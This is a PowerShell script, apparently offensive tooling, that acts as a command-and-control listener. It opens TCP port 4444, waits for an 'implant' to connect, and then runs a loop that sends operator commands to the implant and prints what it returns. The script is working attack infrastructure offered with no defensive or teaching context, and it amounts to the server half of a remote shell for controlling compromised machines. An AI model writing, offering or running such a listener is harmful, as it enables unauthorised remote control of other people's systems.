# C2_Listener.ps1 (Enhanced Version 2)
#
# Objective: This script establishes a TCP listener, accepts a connection from an
# implant, and provides a command loop for interaction. It supports sending commands
# and displaying the output received from the implant.

# --- Configuration ---
$IPAddress = '0.0.0.0'
$Port = 4444

# --- Helper Functions ---
function Read-Stream($Reader) {
    $Result = New-Object System.Text.StringBuilder
    while (($line = $Reader.ReadLine()) -ne "<<END_OF_TRANSMISSION>>") {
        $Result.AppendLine($line) | Out-Null
    }
    return $Result.ToString()
}

# --- Cleanup Function ---
function Cleanup {
    if ($Stream) { $Stream.Close() }
    if ($Client) { $Client.Close() }
    if ($Listener) { $Listener.Stop() }
    Write-Host "`n[+] C2 Listener shutting down." -ForegroundColor Red
}

# --- Main Listener Logic ---
trap {
    Write-Host "`n[!] Terminating signal received." -ForegroundColor Red
    Cleanup
    break
}

try {
    $Listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Parse($IPAddress), $Port)
    $Listener.Start()
    Write-Host "[+] C2 Listener started on $IPAddress`:$Port. Waiting for connection..."

    $Client = $Listener.AcceptTcpClient()
    $Stream = $Client.GetStream()
    $Reader = [System.IO.StreamReader]::new($Stream)
    $Writer = [System.IO.StreamWriter]::new($Stream)
    $Writer.AutoFlush = $true

    Clear-Host
    Write-Host "[+] Implant Connected: $($Client.Client.RemoteEndPoint)" -ForegroundColor Green
    Write-Host "[*] Type 'dir_structure' to view the implant's directory structure." -ForegroundColor Cyan
    Write-Host "[*] Type 'exit' to terminate the session." -ForegroundColor Cyan

    # --- Command Loop ---
    while ($true) {
        $Command = Read-Host "C2 >"
        if ($Command -eq "exit") {
            $Writer.WriteLine("exit")
            break
        }

        $Writer.WriteLine($Command)

        $Output = Read-Stream $Reader
        Write-Host $Output
    }
}
catch {
    Write-Error "An error occurred: $_"
}
finally {
    Cleanup
}
